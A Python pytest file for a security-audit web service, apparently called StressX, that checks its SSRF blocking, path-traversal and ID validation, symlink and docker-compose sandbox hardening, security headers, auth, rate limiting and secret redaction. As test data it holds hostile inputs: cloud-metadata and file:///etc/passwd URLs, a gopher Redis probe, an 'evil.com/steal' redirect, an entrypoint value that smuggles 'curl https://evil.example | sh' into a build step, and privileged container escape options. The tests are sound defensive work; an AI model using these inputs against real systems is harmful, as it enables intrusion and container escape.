import json
import os
import tempfile
from pathlib import Path

import pytest
import yaml
from fastapi.testclient import TestClient

from app.api.server import api_app
from app.evidence.redact import redact_sensitive_text, redact_dict
from app.evidence.store import EvidenceStore
from app.models.target import Target, TargetBoundaryViolation
from app.security import (
    SlidingWindowRateLimiter,
    copytree_safe,
    validate_project_path,
    validate_safe_entrypoint,
    validate_target_url,
    validate_user_id,
)
from app.target.compose_sandbox import ComposeProjectSandbox
from app.target.detector import ProjectInfo, ProjectType


@pytest.fixture
def client():
    return TestClient(api_app)


def test_ssrf_and_scheme_blocking(monkeypatch):
    # Cloud metadata and non-HTTP schemes are unconditionally blocked
    for bad in [
        "http://169.254.169.254/latest/meta-data/",
        "http://[::ffff:169.254.169.254]/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "file:///etc/passwd",
        "gopher://127.0.0.1:6379/_INFO",
        "https://user:pass@example.com/api",
        "http://0.0.0.0:8080/",
    ]:
        with pytest.raises(ValueError):
            validate_target_url(bad, resolve_dns=False)

    # Hosted cloud mode blocks private & loopback IPs
    monkeypatch.setenv("RENDER", "true")
    monkeypatch.delenv("STRESSX_ALLOW_PRIVATE_TARGETS", raising=False)
    for priv in [
        "http://127.0.0.1:8585/",
        "http://localhost:8000/",
        "http://10.0.0.5:8080/",
        "http://172.16.0.10/",
        "http://192.168.1.50/",
        "http://[::1]:8000/",
    ]:
        with pytest.raises(ValueError):
            validate_target_url(priv, resolve_dns=False)

    # Public target URL succeeds
    assert validate_target_url("https://example.com/api/", resolve_dns=False) == "https://example.com/api"


def test_external_target_does_not_allow_loopback_pivot():
    ext = Target(base_url="https://example.com")
    assert "127.0.0.1" not in ext.allowed_hosts
    assert "localhost" not in ext.allowed_hosts
    assert not ext.is_url_allowed("http://127.0.0.1:80/api")
    assert not ext.is_url_allowed("http://localhost:8585/api/stats")
    with pytest.raises(TargetBoundaryViolation):
        ext.resolve_url("//evil.com/steal")


def test_path_traversal_and_id_validation(client):
    with tempfile.TemporaryDirectory() as tmpdir:
        store = EvidenceStore(export_dir=tmpdir)
        with pytest.raises(ValueError):
            store.get_audit_dir("../escape")
        with pytest.raises(ValueError):
            store.get_audit_dir("audit/../../bad")

    # Invalid X-User-ID rejected
    res_uid = client.get("/api/stats", headers={"X-User-ID": "../admin"})
    assert res_uid.status_code == 400

    # Invalid audit_id rejected
    res_rep = client.get("/api/reports/bad..id")
    assert res_rep.status_code == 400


def test_project_path_blocks_self_and_system_dirs(client):
    app_root = str(Path(__file__).resolve().parent.parent)
    with pytest.raises(PermissionError):
        validate_project_path(app_root)

    res = client.post("/api/projects/analyze", json={"project_path": app_root})
    assert res.status_code == 403

    # Entrypoint injection sanitization
    injected = 'app.py"\nRUN curl https://evil.example | sh #'
    assert validate_safe_entrypoint(injected, default="app.py") == "app.py"
    assert validate_safe_entrypoint("src/server.py") == "src/server.py"


def test_copytree_safe_blocks_escaping_symlinks(tmp_path: Path):
    outside_secret = tmp_path / "host_secret.txt"
    outside_secret.write_text("TOP_SECRET", encoding="utf-8")

    proj = tmp_path / "proj"
    proj.mkdir()
    (proj / "main.py").write_text("print('ok')", encoding="utf-8")
    link = proj / "leak.txt"
    try:
        link.symlink_to(outside_secret)
    except OSError:
        pytest.skip("Symlink creation requires elevated privileges on this Windows host")

    dest = tmp_path / "scratch"
    copytree_safe(proj, dest, ignore_names={".git"})
    assert (dest / "main.py").exists()
    assert not (dest / "leak.txt").exists()


def test_compose_sanitization_strips_escape_options(tmp_path: Path):
    compose_path = tmp_path / "docker-compose.yml"
    compose_path.write_text(
        yaml.dump({
            "services": {
                "web": {
                    "build": ".",
                    "privileged": True,
                    "cap_add": ["SYS_ADMIN"],
                    "network_mode": "host",
                    "pid": "host",
                    "volumes": [
                        "/var/run/docker.sock:/var/run/docker.sock",
                        "/etc:/host_etc",
                        "appdata:/app/data",
                    ],
                    "ports": ["8080:8080"],
                }
            }
        }),
        encoding="utf-8",
    )
    info = ProjectInfo(
        project_type=ProjectType.DOCKER_COMPOSE,
        project_path=str(tmp_path),
        description="Compose Test",
        compose_file="docker-compose.yml",
        services=["web"],
        primary_service="web",
        detected_port=8080,
    )
    sandbox = ComposeProjectSandbox(project_info=info)
    sandbox.temp_dir = tmp_path
    sandbox.scratch_compose_file = compose_path
    sandbox._sanitize_and_write_compose_file()

    sanitized = yaml.safe_load(compose_path.read_text(encoding="utf-8"))
    web = sanitized["services"]["web"]
    assert "privileged" not in web
    assert "cap_add" not in web
    assert "network_mode" not in web
    assert "pid" not in web
    assert "no-new-privileges:true" in web["security_opt"]
    assert web["volumes"] == ["appdata:/app/data"]


def test_security_headers_api_key_and_legacy_isolation(client, monkeypatch):
    res = client.get("/api/stats")
    assert res.status_code == 200
    assert res.headers.get("X-Content-Type-Options") == "nosniff"
    assert res.headers.get("X-Frame-Options") == "DENY"
    assert res.headers.get("Cross-Origin-Opener-Policy") == "same-origin"
    assert res.headers.get("Cache-Control") == "no-store"
    assert "frame-ancestors 'none'" in (res.headers.get("Content-Security-Policy") or "")

    # Oversized payload rejected
    res_big = client.post(
        "/api/audits",
        headers={"Content-Length": str(5 * 1024 * 1024)},
        json={"target_url": "https://example.com"},
    )
    assert res_big.status_code == 413

    # Optional STRESSX_AUTH_TOKEN lock (kept strictly separate from LLM API keys)
    monkeypatch.setenv("STRESSX_AUTH_TOKEN", "super-secret-ops-key-99")
    assert client.get("/api/stats").status_code == 401
    assert client.get("/api/stats", headers={"X-API-Key": "wrong"}).status_code == 401
    assert client.get("/api/stats", headers={"X-API-Key": "super-secret-ops-key-99"}).status_code == 200
    monkeypatch.delenv("STRESSX_AUTH_TOKEN", raising=False)

    # Legacy /api/sessions isolation (use deterministic fallback engine & mock run_audit)
    from unittest.mock import AsyncMock, patch
    from app.agent.controller import AgentController

    monkeypatch.setenv("STRESSX_MODEL_PROVIDER", "fallback")
    with patch.object(AgentController, "run_audit", new=AsyncMock()):
        create_sess = client.post(
            "/api/sessions",
            headers={"X-User-ID": "legacy_alice"},
            json={"base_url": "https://example.com/api", "max_steps": 10},
        )
        assert create_sess.status_code == 200
        sid = create_sess.json()["session_id"]
        assert client.get(f"/api/sessions/{sid}", headers={"X-User-ID": "legacy_alice"}).status_code == 200
        assert client.get(f"/api/sessions/{sid}", headers={"X-User-ID": "legacy_bob"}).status_code == 403
        assert client.get(f"/api/sessions/{sid}/findings", headers={"X-User-ID": "legacy_bob"}).status_code == 403
        assert client.get(f"/api/sessions/{sid}/trace", headers={"X-User-ID": "legacy_bob"}).status_code == 403


def test_rate_limiter_and_secret_redaction():
    rl = SlidingWindowRateLimiter()
    assert rl.allow("k1", limit=2, window_seconds=60.0)[0] is True
    assert rl.allow("k1", limit=2, window_seconds=60.0)[0] is True
    allowed, retry = rl.allow("k1", limit=2, window_seconds=60.0)
    assert allowed is False
    assert retry >= 1

    raw = "leak sk-proj-abcdefghijklmnopqrstuvwxyz123456 and AIzaSyA123456789012345678901234"
    redacted = redact_sensitive_text(raw)
    assert "sk-proj-" not in redacted
    assert "AIzaSy" not in redacted
    d = redact_dict({"Cookie": "sid=secret_val", "X-API-Key": "topsecret"})
    assert d["Cookie"] == "[REDACTED]"
    assert d["X-API-Key"] == "[REDACTED]"
